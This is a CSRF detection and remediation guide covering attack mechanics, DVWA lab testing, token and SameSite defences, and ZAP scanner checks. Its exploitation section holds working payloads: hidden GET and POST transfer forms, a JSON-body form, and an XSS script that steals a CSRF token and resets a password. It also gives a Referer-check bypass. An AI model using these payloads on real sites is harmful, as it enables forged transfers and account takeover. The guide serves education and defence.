# Cross-Site Request Forgery (CSRF) — CWE-352 Detection & Remediation Guide

## What Is CSRF?
Cross-Site Request Forgery (CSRF) forces an authenticated user to submit unintended requests. The browser automatically includes cookies, so the server can't distinguish legitimate from forged requests.

## OWASP Classification
- **OWASP Top 10**: A01:2021 — Broken Access Control
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **CVSS typical range**: 4.3–8.0 (Medium to High)

## How CSRF Works
1. User authenticates to `bank.com` → gets session cookie
2. User visits `evil.com` (another tab or phishing link)
3. `evil.com` auto-submits a hidden form to `bank.com/transfer`
4. Browser sends request with user's session cookie
5. `bank.com` processes it because the session is valid

## Exploitation Techniques

### GET-based CSRF
```html
<!-- Image tag triggers GET request automatically -->
<img src="https://bank.com/transfer?to=attacker&amount=10000" width="0" height="0">

<!-- Iframe (hidden) -->
<iframe src="https://bank.com/transfer?to=attacker&amount=10000" style="display:none"></iframe>
```

### POST-based CSRF
```html
<!-- Auto-submitting hidden form -->
<form action="https://bank.com/transfer" method="POST" id="csrf-form">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
<script>document.getElementById('csrf-form').submit();</script>
```

### JSON-based CSRF
```html
<!-- Works if server accepts text/plain content-type without CORS preflight -->
<form action="https://api.bank.com/transfer" method="POST" enctype="text/plain">
  <input name='{"to":"attacker","amount":10000,"ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

### CSRF + XSS Combo
If you find XSS on the target, you can extract CSRF tokens and forge any request:
```javascript
// XSS payload that reads CSRF token and submits forged request
var xhr = new XMLHttpRequest();
xhr.open('GET', '/profile', false);
xhr.send();
var token = xhr.responseText.match(/csrf_token" value="([^"]+)"/)[1];
var form = new XMLHttpRequest();
form.open('POST', '/change-password', false);
form.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
form.send('csrf_token=' + token + '&new_password=hacked');
```

### DVWA CSRF Testing
- **CSRF page** (`/vulnerabilities/csrf/`): The password change form has no anti-CSRF token on Low security
- Exploit: Create an HTML page with a hidden form that auto-submits a password change to DVWA
- On Medium security: DVWA checks the `Referer` header — bypass by hosting exploit on same domain or using a data: URI

## Remediation

### Synchronizer Token Pattern
```html
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value="a1b2c3d4e5...">
  ...
</form>
```
Server validates the token matches the session on every state-changing request.

### SameSite Cookie Attribute
```http
Set-Cookie: session=abc123; SameSite=Lax; Secure; HttpOnly
```
- **Strict**: Never sent cross-site (may break legitimate flows)
- **Lax**: Sent for top-level GET navigations only — good default
- **None**: Always sent (requires Secure flag)

### Custom Request Headers
For AJAX: require `X-Requested-With: XMLHttpRequest`. Browsers enforce CORS preflight for custom headers, blocking cross-origin requests.

## ZAP Detection
- **Scanner Plugin ID 10202**: Absence of Anti-CSRF Tokens
- **Scanner Plugin ID 20012**: Anti-CSRF Tokens Check
